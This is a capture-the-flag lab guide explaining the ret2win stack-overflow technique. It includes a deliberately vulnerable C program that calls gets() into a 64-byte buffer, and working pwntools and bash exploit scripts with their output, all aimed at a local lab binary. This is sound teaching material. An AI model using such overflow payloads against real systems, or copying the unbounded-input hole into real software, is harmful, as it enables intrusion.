# ret2win (stack overflow to a win function)

> **Category:** PWN · Stack · **Difficulty:** Beginner · **Owner:** P3 · **Lab demo:** `solves/s01_ret2win.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [Stack variable overwrite](../stack-variable-overwrite/README.md) · [ret2libc (leak libc, return to system)](../ret2libc/README.md) · [Stack canary bypass](../stack-canary-bypass/README.md)
> **Practice first:** exercise P01 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** A stack buffer overflow lets you overwrite the saved return address; the binary already contains a function (`win`, `flag`, `shell`) that prints the flag.
- **Objective:** Make the vulnerable function return into `win()`.
- **Concepts:** Stack frames, return address, little-endian addresses, offsets.
- **Typical difficulty:** Beginner: the classic first PWN challenge.

## Recognition

- `gets`, `scanf("%s")`, `read(0, buf, big)` into a small stack buffer.
- A function that is never called normally (`win`, `print_flag`).
- `checksec`: no canary, no PIE (fixed addresses).
- Crash (`Segmentation fault`) with long input.

## Prerequisites

- Stack frame (x86-64, frame pointer): `[buffer ... ][saved rbp 8B][return address 8B]`. Offset to the return address = buffer distance below rbp + 8.
- `p64(addr)` packs an address as 8 little-endian bytes.
- Calling functions that use SSE (printf, system) needs a 16-byte aligned stack: add one `ret` gadget before the target if it crashes inside `movaps`.

## Tools

| Tool | When / why | Key command |
|---|---|---|
| checksec | Which protections are on | `checksec --file=./chall` |
| objdump / Ghidra | Read vuln(): buffer size, input call, win() | `objdump -d -M intel ./chall \| less` |
| gdb + pwndbg/GEF | See registers/stack at the crash, check offsets | `gdb ./chall` → `cyclic 200` → `r` → `cyclic -l $rsp` |
| pwntools | Talk to the process/server, pack addresses, find gadgets | `from pwn import *; p64(addr); process('./chall')` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)
- `challenges/pwn/scripts/find_offset.py ./chall` (static) or `--cyclic` (crash + core file)
- `challenges/pwn/scripts/exploit_template.py ./chall > exploit.py` (local / GDB / REMOTE skeleton)

## Solving workflow

1. `checksec`: canary off? PIE off? (PIE on → you need a leak first.)
2. Find win: `nm ./chall | grep win` or the triage script.
3. Find the offset: static (`lea rax,[rbp-0x40]` → 0x40+8 = 72) or cyclic pattern + crash.
4. Payload = `b'A'*offset + p64(ret) + p64(win)`; send it.
5. If it crashes inside `win`, add/remove the `ret` alignment gadget.

**If that fails:**
- win needs arguments → set rdi/rsi with `pop rdi; ret` gadgets first.
- PIE on → leak an address, then add the offset of win.

## Worked example (verified in the local lab)

`vuln()` reads a name with `gets()` into a 64-byte buffer; `win()` prints the flag. No canary, no PIE.

Challenge files (`public/01/`): `01_ret2win.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/01_ret2win.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/01_ret2win.c`_

```c
#define WITH_FLAG_FUNCTION
#include "common.h"
/* ret2win: overflow a stack buffer and return into win(). Built: no canary, no PIE. */
void win(void) { puts("You reached win()!"); print_flag(); exit(0); }

void vuln(void) {
    char name[64];
    printf("What's your name? ");
    gets(name);                       /* no length limit */
    printf("Hello, %s\n", name);
}

int main(void) { setup(); vuln(); puts("Bye."); return 0; }
```
<!-- END lab-source src/01_ret2win.c -->

<!-- BEGIN demo-code s01 -->
_File: `challenges/pwn/scripts/lab/solves/s01_ret2win.py`_

```python
"""01 ret2win: overflow name[64] in vuln() and overwrite the saved return address with win()."""
from common import start, chall, step, show, done, find_flag, buffer_offset, protections
from pwn import p64, ROP

elf, path, _ = chall("01")
show("protections", protections(elf))
step("Offset from the buffer to the saved return address (from the disassembly of vuln)")
off = buffer_offset(path)
show("offset", off)
ret = ROP(elf).find_gadget(["ret"])[0]          # extra `ret` keeps the stack 16-byte aligned for printf/fopen
show("win()", hex(elf.symbols["win"]))
show("ret gadget (alignment)", hex(ret))
payload = b"A" * off + p64(ret) + p64(elf.symbols["win"])
step(f"Send {len(payload)} bytes: padding + ret + win")
_, io = start("01")
io.sendlineafter(b"name? ", payload)
out = io.recvall(timeout=3)
show("program output", out.decode(errors="replace")[-120:])
done(find_flag(out))
```
<!-- END demo-code s01 -->

Output of the verified run:

<!-- BEGIN demo-output s01 -->
```text
$ python3 solves/s01_ret2win.py
protections: arch=amd64 RELRO=Partial canary=False NX=True PIE=False
[*] Offset from the buffer to the saved return address (from the disassembly of vuln)
    disassembly: 4013ae:	lea    rax,[rbp-0x40]  ->  buffer at rbp-0x40
    offset: 72
    win(): 0x401368
    ret gadget (alignment): 0x40101a
[*] Send 88 bytes: padding + ret + win
    program output: lo, AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA@
You reached win()!
FLAG{return_to_win}
[+] FLAG: FLAG{return_to_win}
```
<!-- END demo-output s01 -->

**Why it works:** 72 bytes fill the buffer and saved rbp; the next 8 bytes replace the return address, so `vuln` returns to the `ret` gadget and then into `win()`.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s01 -->
_File: `challenges/pwn/scripts/lab/solves/s01_ret2win.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 01 ret2win from a Kali terminal: checksec, cyclic offset with gdb, addresses with nm/ROPgadget, payload piped in.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
cd ../public/01
checksec --file=./chall 2>&1 | grep -E 'RELRO|Stack|Canary|NX|PIE'
echo "[*] crash with a cyclic pattern in gdb, read the 8 bytes at rsp (the would-be return address)"
pwn cyclic 200 > /tmp/p01
top=$(gdb -q -batch -ex 'run < /tmp/p01' -ex 'x/gx $rsp' ./chall 2>/dev/null | awk '/^0x/{print $2}' | tail -1)
off=$(pwn cyclic -l "0x${top: -8}")
echo "    rsp holds $top -> offset $off"
win=$(nm ./chall | awk '$3=="win"{print "0x"$1}')
ret=$(ROPgadget --binary ./chall --only ret | awk '/: ret$/ && !f {print $1; f=1}')
echo "[*] win() at $win, ret gadget at $ret (stack alignment)"
python3 -c "import sys,struct; sys.stdout.buffer.write(b'A'*$off + struct.pack('<QQ', $ret, $win) + b'\n')" > /tmp/pay01
./chall < /tmp/pay01 | tee /tmp/o01 | tail -2
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o01 | head -1)"
```
<!-- END demo-kali s01 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s01 -->
```text
$ bash solves/s01_ret2win.sh
RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
[*] crash with a cyclic pattern in gdb, read the 8 bytes at rsp (the would-be return address)
    rsp holds 0x6161617461616173 -> offset 72
[*] win() at 0x0000000000401368, ret gadget at 0x000000000040101a (stack alignment)
FLAG{return_to_win}

[+] FLAG: FLAG{return_to_win}
```
<!-- END demo-kali-output s01 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Offset = buffer size (forgetting the 8 bytes of saved rbp).
- Sending `sendline` when the program uses `read` with an exact size (extra newline).
- Crash inside printf/system: stack alignment.

### Advanced techniques and variations

- Partial overwrite of the return address when PIE is on (last 12 bits are fixed).
- ret2win with arguments (32-bit: arguments on the stack; 64-bit: registers).

## Quick reference

| Clue / situation | First action |
|---|---|
| `gets` + `win()` + no canary/PIE | `A*off + ret + win` |
| Crash in `movaps` | Add a `ret` gadget |
